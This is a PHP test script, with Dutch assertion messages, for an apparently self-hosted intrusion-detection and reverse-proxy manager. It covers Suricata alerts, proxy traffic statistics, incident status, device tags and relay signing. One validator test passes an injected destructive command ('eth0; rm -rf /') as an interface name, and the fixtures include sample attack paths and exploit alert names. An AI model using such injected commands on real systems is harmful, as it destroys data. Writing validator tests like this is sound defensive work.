foreach (['proxy_on', 'nids_on', 'nids_profile', 'nids_iface', 'nids_min_sev', 'ids_enabled', 'suricata_on'] as $k) {
    $nk[$k] = setting($k, null);
}
save_setting('proxy_on', '1');
save_setting('nids_on', '1');
save_setting('nids_profile', 'web');
save_setting('nids_iface', 'auto');
ProxyGuard::setRole($nh, true, 'test');
ok(Nids::agentLines($nh) === [], 'Suricata (proxynetwerk): een oudere agent krijgt niets');
q("UPDATE hosts SET agent_version = '1.101.0' WHERE id = ?", [$nh]);
ok(Nids::agentLines($nh) === ["0\tnids\ton\tweb\tauto"], 'Suricata (proxynetwerk): regel voor de agent');
ok(Nids::cleanIface('Podman1, br-1a2b3c') === 'podman1,br-1a2b3c' && Nids::cleanIface('') === 'auto' && Nids::cleanIface('eth0; rm -rf /') === null, 'Suricata (proxynetwerk): interfaces gecontroleerd');
save_setting('nids_min_sev', '2');
save_setting('ids_enabled', '1');
save_setting('suricata_on', '1');
$al = [['2026-11-14T10:00:00', '198.51.100.44', 4444, '10.89.0.5', 80, 'TCP', 2012345, 'ET WEB_SERVER SQL Injection', 'Web Application Attack', 1, 'allowed'],
    ['2026-11-14T10:00:01', '198.51.100.45', 4444, '10.89.0.5', 80, 'TCP', 2099999, 'ET INFO something', 'Misc activity', 3, 'allowed']];
Nids::fromAgent($nH, ['nids' => ['state' => 'ok', 'mem' => 3000, 'profile' => 'web', 'rules' => 41000, 'ifaces' => ['podman1', 'bad iface'], 'found' => ['podman1'], 'alerts' => $al]]);
$ns = Nids::status($nh);
ok($ns['state'] === 'ok' && $ns['ifaces'] === ['podman1'] && $ns['seen'] === 2 && $ns['kept'] === 1 && $ns['total'] === 1, 'Suricata (proxynetwerk): status opgeslagen, ernst 3 onder de drempel weggelaten');
ok((int) q("SELECT COUNT(*) FROM ids_incidents WHERE host_id = ? AND type = 'suricata'", [$nh])->fetchColumn() === (Suricata::on() ? 1 : 0), 'Suricata (proxynetwerk): melding boven de drempel wordt een IDS-incident');
save_setting('nids_on', '0');
ok(Nids::agentLines($nh) === ["0\tnids\toff\tbalanced\tauto"], 'Suricata (proxynetwerk): uitgezet = de agent haalt de container weg');
$stdN = ProxyAdvice::standard(['servers' => 1, 'swag' => true, 'sites' => 1, 'admin' => 0, 'paths' => 0, 'mem' => 1000, 'waf_days' => 0, 'waf_events' => 0, 'waf_sure' => 0, 'waf_strict' => 0, 'apps' => [], 'bridges' => []]);
ok($stdN['av_on']['value'] === false && $stdN['nids_on']['value'] === true && $stdN['nids_profile']['value'] === 'balanced' && $stdN['nids_min_sev']['value'] === '2',
    'advies: 1000 MB vrij = geen ClamAV maar wel Suricata, gebalanceerd, vanaf ernst 2');
$psN = ProxyAdvice::parseSet(json_encode(['fields' => ['nids_on' => ['value' => true, 'reason' => 'x'], 'nids_profile' => ['value' => 'full', 'reason' => 'y'], 'nids_min_sev' => ['value' => 2, 'reason' => 'z']]]),
    ProxyAdvice::standard(['mem' => 500] + ['servers' => 1, 'swag' => true, 'sites' => 1, 'admin' => 0, 'paths' => 0, 'waf_days' => 0, 'waf_events' => 0, 'waf_sure' => 0, 'waf_strict' => 0, 'apps' => [], 'bridges' => []]));
ok($psN['fields']['nids_on']['source'] === 'standard' && $psN['fields']['nids_on']['value'] === false && $psN['fields']['nids_profile']['value'] === 'full' && $psN['fields']['nids_min_sev']['source'] === 'standard',
    'advies: AI mag Suricata niet aanzetten bij te weinig geheugen; ernst moet een geldige keuze zijn');
$fl = ProxyAdvice::fill(false, 'test');
ok(isset($fl['fields']['proxy_lan_extra'], $fl['fields']['nids_iface']) && $fl['fields']['nids_iface']['value'] === 'auto', 'advies: ook de vrije velden (extra netwerken, interface) krijgen een advies');
foreach ($nk as $k => $v) {
    $v === null ? q('DELETE FROM settings WHERE name = ?', [$k]) : save_setting($k, (string) $v);
}
q('DELETE FROM ids_incidents WHERE host_id = ?', [$nh]);
q('DELETE FROM hosts WHERE id = ?', [$nh]);

section('Statistieken van de reverse proxy (1.264.0)');
q("INSERT INTO hosts (name, address, mode, proxy_role) VALUES ('ci-pxstat', '10.0.0.88', 'agent', 1)");
$pxh = (int) db()->lastInsertId();
$pxHost = q('SELECT * FROM hosts WHERE id = ?', [$pxh])->fetch();
foreach (['proxy_traffic', 'proxy_paths', 'proxy_uniq'] as $tb) {
    q("DELETE FROM $tb");
}
q("DELETE FROM waf_events WHERE host_id = ?", [$pxh]);
// 1.269.0: waarom er geen tellingen zijn, per proxyserver
$enWas = setting('ids_enabled', '0');
save_setting('ids_enabled', '1');
q("UPDATE hosts SET agent_version = '1.101.0' WHERE id = ?", [$pxh]);
$w1 = ProxyStats::why([$pxh], false);
q("UPDATE hosts SET agent_version = '1.103.0' WHERE id = ?", [$pxh]);
$w2 = ProxyStats::why([$pxh], false);
q("INSERT INTO weblog_state (host_id, src, path, err, seen_at, full) VALUES (?, 'swag', '/opt/swag/log/nginx/access.log', NULL, NOW(), 0)
   ON DUPLICATE KEY UPDATE path = VALUES(path), err = NULL, seen_at = NOW(), full = 0", [$pxh]);
$w3 = ProxyStats::why([$pxh], true);
ok(($w1[0]['lvl'] ?? '') === 'bad' && str_contains($w1[0]['text'] ?? '', '1.103.0') && str_contains($w2[0]['text'] ?? '', 'proxylog')
    && ($w3[0]['lvl'] ?? '') === 'info' && str_contains($w3[0]['text'] ?? '', 'rzsense.log'), 'proxy-statistieken: per server de reden (te oude agent, nog geen log, geen sites zonder rzsense.log)');
save_setting('ids_enabled', $enWas);
q("DELETE FROM weblog_state WHERE host_id = ?", [$pxh]);
// Via de gewone weg van de agent (weblog → swag → stat); ook als het IDS uit staat
$idsWas = setting('ids_mode', 'off');
save_setting('ids_mode', 'off');
WebLog::process($pxHost, ['swag' => ['path' => '/config/log/nginx/rzsense.log', 'kind' => 'swag', 'full' => 1, 'ips' => [], 'stat' => [
    // site => [totaal, 2xx, 3xx, 4xx-overig, 403, 404, 429, 444, 5xx, waarvan 403 door een slechte bot]
    't' => ['vaultwarden.example.nl' => [100, 70, 5, 2, 12, 4, 3, 0, 4, 2], 'blog.example.nl' => [50, 40, 0, 0, 5, 5, 0, 0, 0, 0], '-' => [10, 0, 0, 0, 0, 0, 0, 10, 0, 0]],
    // [site, pad, hits, tegengehouden, 403, bot]
    'p' => [['vaultwarden.example.nl', '/admin', 8, 8, 8, 0], ['vaultwarden.example.nl', '/.env', 4, 4, 4, 2], ['blog.example.nl', '/wp-login.php?pwd=geheim', 9, 5, 5, 0], ['x', 'geen-pad', 1, 1, 1, 0]],
    'u' => 37]]]);
save_setting('ids_mode', $idsWas);
ok((int) q('SELECT SUM(total) FROM proxy_traffic')->fetchColumn() === 160 && (int) q('SELECT n FROM proxy_uniq')->fetchColumn() === 37
    && !q("SELECT 1 FROM proxy_paths WHERE path LIKE '%geheim%' OR path NOT LIKE '/%'")->fetchColumn(), 'proxy-statistieken: opgeslagen via het weblog (ook met IDS uit), zonder querystring of ongeldig pad');
// Site Vaultwarden: /admin alleen vanaf het LAN; blog: /.env dichtgezet voor alle sites
ProxyGuard::fromAgent($pxHost, ['proxy' => ['kind' => 'swag', 'engine' => 'podman', 'ctr' => 'swag', 'hook' => 1, 'state' => 'ok', 'sites' => [
    ['name' => 'vaultwarden.*', 'names' => ['vaultwarden.*'], 'up' => 'vaultwarden:80', 'file' => 'vaultwarden.subdomain.conf'],
    ['name' => 'blog.example.nl', 'names' => ['blog.example.nl'], 'up' => 'ghost:2368', 'file' => 'blog.subdomain.conf']]]]);
q('DELETE FROM proxy_vpatch WHERE host_id = ?', [$pxh]);
VPatch::add($pxh, '*', '/.env', 0, 'test', 'user', 'test');
q("INSERT INTO waf_events (host_id, cs_id, at, ip, site, uri, rules, vpatch, blocked) VALUES (?, 990001, NOW(), '203.0.113.9', 'blog.example.nl', '/?q=union', '942100', 0, 1)", [$pxh]);
$ps = ProxyStats::summary('24h');
$rs = array_column($ps['reasons'], 'n', 'k');
ok($ps['has_data'] && $ps['tiles']['total']['n'] === 160 && $ps['tiles']['blocked']['n'] === 17 + 3 + 10 && abs($ps['tiles']['blocked']['pct'] - 18.8) < 0.1
    && $ps['tiles']['passed']['pct'] === round(130 * 100 / 160, 1) && $ps['tiles']['visitors']['n'] === 37,
    'proxy-statistieken: totaal, tegengehouden (403+429+444) en doorgelaten in %, bezoekers');
ok(($rs['lan'] ?? 0) === 8 && ($rs['vpatch'] ?? 0) === 2 && ($rs['bots'] ?? 0) === 2 && ($rs['rate'] ?? 0) === 3 && ($rs['nohost'] ?? 0) === 10 && ($rs['waf'] ?? 0) === 1
    && ($rs['other'] ?? 0) === 17 - 2 - 8 - 2 - 1, 'proxy-statistieken: redenen (alleen-LAN, dichtgezet pad, bots, rate limit, geen hostnaam, WAF, overig): ' . json_encode($rs));
ok(abs(array_sum(array_column($ps['reasons'], 'pct')) - 100) < 0.5 && $ps['status']['2xx'] === 110 && $ps['status']['5xx'] === 4 && $ps['status']['4xx'] === 2 + 17 + 9 + 3 + 10,
    'proxy-statistieken: percentages per reden tellen op tot 100, statuscodes');
ok($ps['paths'][0]['path'] === '/wp-login.php' && $ps['paths'][0]['hits'] === 9 && abs($ps['paths'][0]['pct'] - 55.6) < 0.1 && $ps['top_sites'][0]['site'] === 'vaultwarden.example.nl'
    && in_array('blog.example.nl', $ps['sites'], true) && !in_array('-', $ps['sites'], true) && count($ps['chart']) === 24 && array_sum(array_column($ps['chart'], 'blocked')) === 30,
    'proxy-statistieken: top-paden met % tegengehouden, sites, keuzelijst zonder "-", grafiek per uur');
$pb = ProxyStats::summary('7d', 'blog.example.nl');
ok($pb['tiles']['total']['n'] === 50 && $pb['tiles']['visitors'] === null && $pb['extra'] === null && count($pb['chart']) === 7 && array_column($pb['paths'], 'site') === ['blog.example.nl'],
    'proxy-statistieken: één site (7 dagen per dag, zonder bezoekers en extra\'s)');
// Vorige periode: gisteren (24-48 uur geleden) 80 verzoeken
q("INSERT INTO proxy_traffic (host_id, hour, site, total, s2) VALUES (?, NOW() - INTERVAL 30 HOUR, 'blog.example.nl', 80, 80)", [$pxh]);
$ps = ProxyStats::summary('24h');
ok($ps['tiles']['total']['prev'] === 80 && $ps['tiles']['passed']['prev_pct'] === 100.0, 'proxy-statistieken: vergelijking met de vorige periode');
q("UPDATE proxy_traffic SET hour = NOW() - INTERVAL 70 DAY WHERE total = 80");
ProxyStats::purge();
ok(!q('SELECT 1 FROM proxy_traffic WHERE total = 80')->fetchColumn(), 'proxy-statistieken: ouder dan 62 dagen opgeruimd');
q('DELETE FROM hosts WHERE id = ?', [$pxh]);

section('Status van een melding in één oogopslag (1.265.0)');
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-status', '10.0.0.89', 'agent')");
$sh = q('SELECT * FROM hosts WHERE id = ?', [(int) db()->lastInsertId()])->fetch();
$modeWas = setting('ids_mode', 'off');
save_setting('ids_mode', 'block');
save_setting('suricata_block', '1');
$sur = static fn($ip, $sid, $sig, $cat, $sev) => Suricata::process($sh, [['2026-11-15T10:00:00+0100', $ip, 40000, '10.89.2.3', 80, 'TCP', $sid, $sig, $cat, $sev, 'allowed']]);
$oOf = static function (string $ip) use ($sh): array {
    $i = q('SELECT * FROM ids_incidents WHERE host_id = ? AND ip = ? ORDER BY id DESC LIMIT 1', [$sh['id'], $ip])->fetch();
    return $i ? Protect::describe($i)['outcome'] : ['k' => 'geen'];
};
// Ernst 1 van buiten: geblokkeerd (met de tijd)
$sur('203.0.113.201', 2010001, 'ET EXPLOIT test', 'Attempted Administrator Privilege Gain', 1);
$o = $oOf('203.0.113.201');
ok($o['k'] === 'blocked' && $o['until'] !== null, 'status: ernst 1 van buiten = geblokkeerd tot …');
// Ernst 2, standaard (alleen ernst 1): alleen gemeld, doorgelaten
save_setting('suricata_block_sev', '1');
$sur('203.0.113.202', 2403423, 'ET CINS Active Threat Intelligence Poor Reputation IP group 124', 'Misc Attack', 2);
ok($oOf('203.0.113.202')['k'] === 'notified' && !q("SELECT 1 FROM ids_blocks WHERE ip = '203.0.113.202'")->fetchColumn(), 'status: ernst 2 bij "vanaf ernst 1" = alleen gemeld, niet geblokkeerd');
// Vanaf ernst 2: slechte reputatie wel, beleid (policy) niet
save_setting('suricata_block_sev', '2');
$sur('203.0.113.203', 2403424, 'ET CINS Active Threat Intelligence Poor Reputation IP group 125', 'Misc Attack', 2);
$sur('203.0.113.204', 2013028, 'ET POLICY curl User-Agent Outbound', 'Attempted Information Leak', 2);
ok($oOf('203.0.113.203')['k'] === 'blocked' && $oOf('203.0.113.204')['k'] === 'notified', 'status: "vanaf ernst 2" blokkeert slechte reputatie, geen beleidsregels');
save_setting('suricata_block_sev', '1');
// Eigen netwerk: toegestaan
Ids::raise($sh, 1, 'web_attack', 'swag|192.168.50.7', 'Web: test vanaf 192.168.50.7', 'test', '192.168.50.7');
ok($oOf('192.168.50.7')['k'] === 'allowed', 'status: eigen netwerk = toegestaan');
// Web-aanval die een gewoon antwoord kreeg: mogelijk gelukt (en blokkeren blijft de hoofdstatus als het IP wel geblokkeerd is)
save_setting('ids_mode', 'learn');
Ids::webAttack($sh, 'swag', '203.0.113.205', 'Web: aanvalspad /wp-admin/x.php vanaf 203.0.113.205', 'test', 'Web: aanvalspad', ['ua' => '', 'sites' => [['blog.example.nl', 'ghost:2368', 'ghost', 5, 2]]]);
$o = $oOf('203.0.113.205');
ok($o['k'] === 'maybe' && str_contains((string) $o['text'], '2'), 'status: web-aanval met een gewoon antwoord = doorgelaten, mogelijk gelukt');
save_setting('ids_mode', 'block');
Ids::autoBlock($sh, '203.0.113.205', 'test');
$o = $oOf('203.0.113.205');
ok($o['k'] === 'blocked' && $o['warn'] !== null, 'status: daarna geblokkeerd, met de waarschuwing dat eerder iets een gewoon antwoord kreeg');
// Met de hand vrijgegeven
Ids::unblock((int) q("SELECT id FROM ids_blocks WHERE ip = '203.0.113.201' AND removed_at IS NULL")->fetchColumn(), 'test');
ok($oOf('203.0.113.201')['k'] === 'unblocked', 'status: na deblokkeren = gedeblokkeerd');
// In de lijst (describeAll) en in Pushover dezelfde status
$rows = q('SELECT * FROM ids_incidents WHERE host_id = ?', [$sh['id']])->fetchAll();
$all = Protect::describeAll($rows);
$id202 = (int) q("SELECT id FROM ids_incidents WHERE ip = '203.0.113.202'")->fetchColumn();
ok(($all[$id202]['o']['k'] ?? '') === 'notified' && str_starts_with((string) Protect::pushText($id202), 'Status: 👁 Alleen gemeld'), 'status: zelfde in de lijst en als eerste regel in Pushover');
save_setting('ids_mode', $modeWas);
q("DELETE FROM ids_blocks WHERE ip LIKE '203.0.113.20%'");
q('DELETE FROM hosts WHERE id = ?', [$sh['id']]);

// 1.268.0: route van een aanval in het incidentvenster
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-route', '10.0.0.90', 'agent')");
$rh = q('SELECT * FROM hosts WHERE id = ?', [(int) db()->lastInsertId()])->fetch();
$ri = static function (string $type, string $ip, string $title) use ($rh): array {
    $id = Ids::raise($rh, 1, $type, "$type|$ip", $title, 'test', $ip);
    return q('SELECT i.*, h.name AS host_name FROM ids_incidents i JOIN hosts h ON h.id = i.host_id WHERE i.id = ?', [$id])->fetch() ?: [];
};
$states = static fn(?array $r) => array_column($r['stations'] ?? [], 'state', 'k');
// Brute force zonder geslaagde login: firewall doorgelaten, inloggen gestopt
$bf = $ri('bruteforce', '203.0.113.231', 'Brute force vanaf 203.0.113.231');
$r1 = IncidentRoute::forIncident($bf);
$s1 = $states($r1);
ok(($r1['kind'] ?? '') === 'login' && ($s1['fw'] ?? '') === 'pass' && ($s1['login'] ?? '') === 'stop' && isset($s1['after']), 'route: brute force zonder login = gestopt bij inloggen');
// Al geblokkeerd vóór de aanval: firewall stopt alles, de rest is niet bereikt
q("INSERT INTO ids_blocks (host_id, ip, reason, created_at) VALUES (?, '203.0.113.232', 'test', NOW() - INTERVAL 1 HOUR)", [$rh['id']]);
$wa = $ri('web_payload', '203.0.113.232', 'Webaanval vanaf 203.0.113.232');
$s2 = $states(IncidentRoute::forIncident($wa));
ok(($s2['fw'] ?? '') === 'stop' && ($s2['app'] ?? '') === 'skip' && ($s2['waf'] ?? '') === 'skip', 'route: al geblokkeerd = gestopt bij de firewall, rest niet bereikt');
// Een webshell op dezelfde server binnen het uur erna = verdacht
$ri('webshell', '203.0.113.233', 'Mogelijke webshell');
$wb = $ri('web_payload', '203.0.113.234', 'Webaanval vanaf 203.0.113.234');
q('UPDATE ids_incidents SET created_at = NOW() - INTERVAL 5 MINUTE WHERE id = ?', [$wb['id']]);
$wb['created_at'] = date('Y-m-d H:i:s', time() - 300);
ok(($states(IncidentRoute::forIncident($wb))['after'] ?? '') === 'bad', 'route: webshell binnen een uur erna = verdacht');
// Eigen netwerk: altijd door; geen IP = geen route
ok(($states(IncidentRoute::forIncident($ri('bruteforce', '192.168.1.66', 'Brute force LAN')))['fw'] ?? '') === 'pass'
    && IncidentRoute::forIncident(['ip' => '', 'type' => 'fim']) === null, 'route: eigen netwerk door, zonder IP geen route');
q("DELETE FROM ids_blocks WHERE ip LIKE '203.0.113.23%'");
q('DELETE FROM hosts WHERE id = ?', [$rh['id']]);

// 1.271.0: paden met een eigen token altijd door, en een waarschuwing als RzSense van buiten wordt gebruikt maar dicht staat
$pOnWas = setting('proxy_on', '0');
save_setting('proxy_on', '1');
q("INSERT INTO hosts (name, address, mode, agent_version, proxy_role) VALUES ('ci-rzproxy', '10.0.0.91', 'agent', '1.104.0', 1)");
$rzp = (int) db()->lastInsertId();
$rzpHost = q('SELECT * FROM hosts WHERE id = ?', [$rzp])->fetch();
ProxyGuard::fromAgent($rzpHost, ['proxy' => ['kind' => 'swag', 'hook' => 1, 'state' => 'ok', 'sites' => [
    ['name' => 'rzsense.*', 'names' => ['rzsense.*'], 'up' => 'rzsense:443', 'file' => 'rzsense.subdomain.conf']]]]);
$l104 = ProxyGuard::agentLines($rzp);
q("UPDATE hosts SET agent_version = '1.105.0' WHERE id = ?", [$rzp]);
$l105 = ProxyGuard::agentLines($rzp);
ok(!preg_grep('/^0\tproxy(open|pass|tags)/', $l104)
    && in_array("0\tproxypass\trzsense.*\t/ack.php,/status.php,/hb.php,/assets/app.css,/access.php", $l105, true), 'proxy: bevestigen, statuspagina en heartbeats (en sinds 1.327.0 Toegang aanvragen) van buiten door (alleen agent 1.105.0+)');
q("DELETE FROM login_log WHERE ip = '198.51.100.90'");
$admId = (int) q("SELECT id FROM users ORDER BY id LIMIT 1")->fetchColumn();
q("INSERT INTO login_log (user_id, ok, ip, how, created_at) VALUES (?, 1, '198.51.100.90', 'test', NOW())", [$admId]);
$c1 = ProxyOpen::selfCheck();   // agent 1.105.0: te oud voor de proxy-tags
q("UPDATE hosts SET agent_version = '1.106.0' WHERE id = ?", [$rzp]);
q('DELETE FROM trusted_devices');
$c2 = ProxyOpen::selfCheck();   // geen toegestane apparaten
$tUser = q('SELECT * FROM users ORDER BY id LIMIT 1')->fetch();
q("INSERT INTO trusted_devices (user_id, name, key_hash, created_at, last_seen) VALUES (?, 'ci-telefoon', ?, NOW(), NOW())", [$tUser['id'], hash('sha256', 'x')]);
$tDev = (int) db()->lastInsertId();
$c3 = ProxyOpen::selfCheck();   // apparaat zonder tag
ProxyOpen::deviceSeen(['id' => $tDev, 'user_id' => $tUser['id']]);
$tTag = (string) q('SELECT tag FROM proxy_tags WHERE device_id = ?', [$tDev])->fetchColumn();
$c4 = ProxyOpen::selfCheck();
ok(($c1['status'] ?? '') === 'warn' && str_contains((string) $c1['text'], '1.106.0') && ($c2['status'] ?? '') === 'warn' && str_contains((string) $c2['text'], 'toegestaan apparaat')
    && ($c3['status'] ?? '') === 'ok' && str_contains((string) $c3['text'], 'nog één keer') && ($c4['status'] ?? '') === 'ok' && !str_contains((string) $c4['text'], 'nog één keer'),
    'proxy: waarschuwing als RzSense van buiten gebruikt wordt maar dicht staat (te oude agent, geen apparaat), anders uitleg');
// 1.272.0: toegestane apparaten en de noodlink langs de proxy (proxy-tags)
$l106 = ProxyGuard::agentLines($rzp);
ProxyOpen::doorTag((int) $tUser['id']);
$doorTags = (int) q('SELECT COUNT(*) FROM proxy_tags WHERE device_id IS NULL AND until > NOW()')->fetchColumn();
$tagLine = preg_grep('/^0\tproxytags\trzsense\.\*\t/', ProxyGuard::agentLines($rzp));
ok(preg_match('/^[0-9a-f]{32}$/', $tTag) === 1 && in_array("0\tproxytags\trzsense.*\t$tTag", $l106, true) && $doorTags === 1 && count(explode(',', explode("\t", (string) reset($tagLine))[3])) === 2,
    'proxy: toegestaan apparaat en gebruikte noodlink krijgen een tag; de agent krijgt precies die tags');
q("UPDATE proxy_tags SET until = NOW() - INTERVAL 1 MINUTE WHERE device_id IS NULL");
Stealth::revoke($tDev, null, 'test');
ok(ProxyOpen::tags() === [] && !preg_match('/[0-9a-f]{32}/', implode("\n", preg_grep('/^0\tproxytags/', ProxyGuard::agentLines($rzp)))),
    'proxy: verlopen noodlink en ingetrokken apparaat = tag weg');
// 1.273.0: stand "ruim (apps)" voor apps met een mobiele app; een oudere agent krijgt dan "normaal"
$defHa = ProxyGuard::defaults('ha.*', '192.168.1.5:8123');
$defBlog = ProxyGuard::defaults('blog.*', 'blog:80');
ProxyGuard::fromAgent($rzpHost, ['proxy' => ['kind' => 'swag', 'hook' => 1, 'state' => 'ok', 'sites' => [
    ['name' => 'rzsense.*', 'names' => ['rzsense.*'], 'up' => 'rzsense:443', 'file' => 'rzsense.subdomain.conf'],
    ['name' => 'homeassistant.*', 'names' => ['homeassistant.*'], 'up' => 'homeassistant:8123', 'file' => 'homeassistant.subdomain.conf']]]]);
$haLine = static fn() => (string) current(preg_grep('/^0\tproxysite\thomeassistant\.\*\t/', ProxyGuard::agentLines($rzp)) ?: ['']);
$l106 = $haLine();
q("UPDATE hosts SET agent_version = '1.107.0' WHERE id = ?", [$rzp]);
$l107 = $haLine();
ok($defHa['rate'] === 'app' && $defBlog['rate'] === 'normal' && str_contains($l106, "\tnormal\t") && str_contains($l107, "\tapp\t")
    && ProxyGuard::saveSite($rzp, ['site' => 'blog.*', 'lan_mode' => 'off', 'rate' => 'app', 'bots' => 1], 'test') === null,
    'proxy: Home Assistant standaard ruim (apps), andere sites normaal; agent ouder dan 1.107.0 krijgt normaal');
// 1.274.0: per site "toegestane apparaten mogen er van buiten bij" (alleen apparaattags, niet de noodlink)
q("UPDATE hosts SET agent_version = '1.108.0' WHERE id = ?", [$rzp]);
$dl0 = ProxyGuard::agentLines($rzp);   // schakelaar overal uit: geen regels
ProxyGuard::saveSite($rzp, ['site' => 'homeassistant.*', 'enabled' => 1, 'lan_mode' => 'off', 'rate' => 'app', 'bots' => 1, 'devices' => 1], 'test');
ProxyGuard::saveSite($rzp, ['site' => 'rzsense.*', 'enabled' => 1, 'lan_mode' => 'site', 'rate' => 'normal', 'bots' => 1, 'devices' => 1], 'test');
ProxyGuard::saveSite($rzp, ['site' => 'homeassistant.*', 'enabled' => 1, 'lan_mode' => 'off', 'rate' => 'normal', 'bots' => 1], 'test');   // zonder devices: blijft aan
ProxyOpen::deviceSeen(['id' => $tDev2 = (int) (function () use ($tUser) {
    q("INSERT INTO trusted_devices (user_id, name, key_hash, created_at, last_seen) VALUES (?, 'ci-telefoon2', ?, NOW(), NOW())", [$tUser['id'], hash('sha256', 'y')]);
    return db()->lastInsertId();
})(), 'user_id' => $tUser['id']]);
$devTag = (string) q('SELECT tag FROM proxy_tags WHERE device_id = ?', [$tDev2])->fetchColumn();
ProxyOpen::doorTag((int) $tUser['id']);
$dl1 = ProxyGuard::agentLines($rzp);
$trust = (string) current(preg_grep('/^0\tproxytrust\t/', $dl1) ?: ['']);
q("UPDATE hosts SET agent_version = '1.107.0' WHERE id = ?", [$rzp]);
$dl7 = ProxyGuard::agentLines($rzp);
$buWas = setting('base_url', '');
save_setting('base_url', 'https://rzsense.voorbeeld.nl');
ok(!preg_grep('/^0\tproxy(trust|dev)\t/', $dl0) && in_array("0\tproxydev\thomeassistant.*", $dl1, true) && !in_array("0\tproxydev\trzsense.*", $dl1, true)
    && $trust === "0\tproxytrust\t$devTag" && !preg_grep('/^0\tproxy(trust|dev)\t/', $dl7)
    && ProxyOpen::cookieDomain() === 'voorbeeld.nl' && ProxyOpen::parentDomain('voorbeeld.nl') === 'voorbeeld.nl' && ProxyOpen::parentDomain('10.0.0.5') === '',
    'proxy: toegestane apparaten per site (schakelaar blijft bij opslaan zonder keuze), alleen apparaattags, RzSense-site niet dubbel, oudere agent niets; cookie voor het hele domein');
save_setting('base_url', $buWas);
q('DELETE FROM proxy_tags');
q('DELETE FROM proxy_sites WHERE host_id = ?', [$rzp]);
q("DELETE FROM login_log WHERE ip = '198.51.100.90'");
q('DELETE FROM hosts WHERE id = ?', [$rzp]);

// 1.275.0: IDS-pushmeldingen alleen als je iets moet doen, en de samenvatting
q("INSERT INTO hosts (name, address, mode) VALUES ('ci-push', '10.0.0.92', 'agent')");
$ph = q('SELECT * FROM hosts WHERE id = ?', [(int) db()->lastInsertId()])->fetch();
$pmWas = setting('ids_push_mode', 'action');
save_setting('ids_push_mode', 'action');
$pushed = static fn(string $ip) => (int) q("SELECT COUNT(*) FROM alerts WHERE kind = 'ids' AND title LIKE ?", ['%' . $ip . '%'])->fetchColumn();
$blk = static fn(string $ip) => q("INSERT INTO ids_blocks (host_id, ip, reason, auto, created_by, until) VALUES (?, ?, 'test', 1, 'IDS', NOW() + INTERVAL 1 DAY)", [$ph['id'], $ip]);
$blk('203.0.113.71');
Ids::raise($ph, 2, 'suricata', 'p1', 'Suricata: ET EXPLOIT Apache log4j RCE Attempt (CVE-2021-44228) · 203.0.113.71', 'x', '203.0.113.71');   // geblokkeerd: stil
Ids::raise($ph, 2, 'suricata', 'p2', 'Suricata: ET SCAN iets · 203.0.113.72', 'x', '203.0.113.72');   // niet geblokkeerd: push
Ids::raise($ph, 2, 'webshell', 'p3', 'Webshell op ci-push 203.0.113.74', 'x', null);   // op de server zelf: altijd
q("INSERT INTO vuln_findings (host_id, package, version, source, vuln_id, cve, first_seen) VALUES (?, 'log4j-core', '2.14.1', 'test', 'CVE-2021-44228', 'CVE-2021-44228', NOW())", [$ph['id']]);
$blk('203.0.113.73');
Ids::raise($ph, 2, 'suricata', 'p4', 'Suricata: ET EXPLOIT Apache log4j RCE Attempt (CVE-2021-44228) · 203.0.113.73', 'x', '203.0.113.73');   // lek in eigen software: push
save_setting('ids_push_mode', 'all');
$blk('203.0.113.75');
Ids::raise($ph, 2, 'suricata', 'p5', 'Suricata: ET SCAN ander · 203.0.113.75', 'x', '203.0.113.75');   // alles pushen
ok($pushed('203.0.113.71') === 0 && $pushed('203.0.113.72') === 1 && $pushed('203.0.113.74') === 1 && $pushed('203.0.113.73') === 1 && $pushed('203.0.113.75') === 1,
    'IDS-push: geblokkeerde scanner stil; niet geblokkeerd, op de server zelf, lek in eigen software en "alles pushen" wel');
$dg = IdsPush::digest();
$dtWas = setting('ids_digest_time', '20:00');
save_setting('ids_digest_time', '00:00');
save_setting('ids_digest', '{}');
$c1 = IdsPush::cron();
$c2 = IdsPush::cron();
ok($dg !== null && $dg['n'] >= 5 && $dg['handled'] >= 3 && $dg['open'] >= 1 && str_contains(IdsPush::digestText($dg), '×)') && str_contains(IdsPush::digestText($dg), 'van buiten') && is_string($c1) && $c2 === null,
    'IDS-samenvatting: tellingen, meest geziene aanval, één keer per dag');
save_setting('ids_digest_time', $dtWas);
save_setting('ids_push_mode', $pmWas);
q('DELETE FROM vuln_findings WHERE host_id = ?', [$ph['id']]);
q('DELETE FROM hosts WHERE id = ?', [$ph['id']]);
save_setting('proxy_on', $pOnWas);

// 1.282.0: RzSense Relay: handtekening en doorgegeven IP, netwerken, overstappen, pin per adres, onderdrukken
section('Relay');
$rlKey = bin2hex(random_bytes(32));
$rlKid = substr(hash_hmac('sha256', 'id', (string) hex2bin($rlKey)), 0, 16);
q("INSERT INTO hosts (name, address, mode, enabled, relay_on, relay_port, agent_key, agent_key_id, agent_key_seen, agent_seen) VALUES ('ci-relay', '', 'agent', 1, 0, 8444, ?, ?, 1, NOW())", [$rlKey, $rlKid]);
$rlId = (int) db()->lastInsertId();
$rlHost = q('SELECT * FROM hosts WHERE id = ?', [$rlId])->fetch();
$rlPin = base64_encode(hash('sha256', 'ci-relay-spki', true));
Relay::fromAgent($rlHost, ['relay' => ['pin' => $rlPin, 'port' => 8444, 'ips' => ['192.168.50.10', 'nonsense'], 'ver' => '1.0', 'st' => ['req' => 5, 'up' => 'https://rz.example.lan']]]);
$rd = Relay::data($rlId);
ok((int) q('SELECT relay_on FROM hosts WHERE id = ?', [$rlId])->fetchColumn() === 1 && $rd['pin'] === $rlPin && $rd['ips'] === ['192.168.50.10'] && $rd['st']['req'] === 5,
    'relay: de relay-container meldt zich (pin, poort, alleen geldige adressen)');
$rlSign = static function (string $for, int $ts, string $target, string $key) {
    $_SERVER['HTTP_X_RZ_RELAY'] = substr(hash_hmac('sha256', 'id', (string) hex2bin($key)), 0, 16);
    $_SERVER['HTTP_X_RZ_RELAY_FOR'] = $for;
    $_SERVER['HTTP_X_RZ_RELAY_TS'] = (string) $ts;
    $_SERVER['REQUEST_METHOD'] = 'POST';
    $_SERVER['SCRIPT_NAME'] = '/sub/api.php';
    $_SERVER['QUERY_STRING'] = 'action=agent';
    $_SERVER['HTTP_X_RZ_RELAY_SIG'] = hash_hmac('sha256', Relay::message((string) $ts, $for, 'POST', $target, hash('sha256', '')), (string) hex2bin(Relay::signKey($key)));
    Relay::reset();
};
$_SERVER['REMOTE_ADDR'] = '203.0.113.9';
$rlSign('192.168.50.21', time(), 'api.php?action=agent', $rlKey);
$cur = Relay::current();
